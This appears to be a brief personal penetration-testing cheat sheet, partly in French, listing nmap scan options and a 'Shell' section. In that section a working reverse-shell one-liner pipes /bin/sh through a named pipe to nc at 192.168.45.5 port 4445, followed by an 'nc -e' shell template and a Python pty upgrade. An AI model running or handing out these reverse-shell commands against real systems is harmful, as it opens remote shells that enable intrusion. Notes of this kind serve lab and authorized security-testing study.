# Enumeration 

## # nmap
nmap -sC -sT -A <>
nmap -sS <>
nmap -p <> --script=<nom du script>
nmap -Pn <> forcer le scan meme si la cible ne réponds pas au Ping.

## Enum4linux



# Shell
## ReverseShell
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.45.5 4445 >/tmp/f

### Nc
nc <IP> <Port> -e <Shell>

## Shell with Python
python3 -c "import pty; pty.spawn('/bin/bash')"
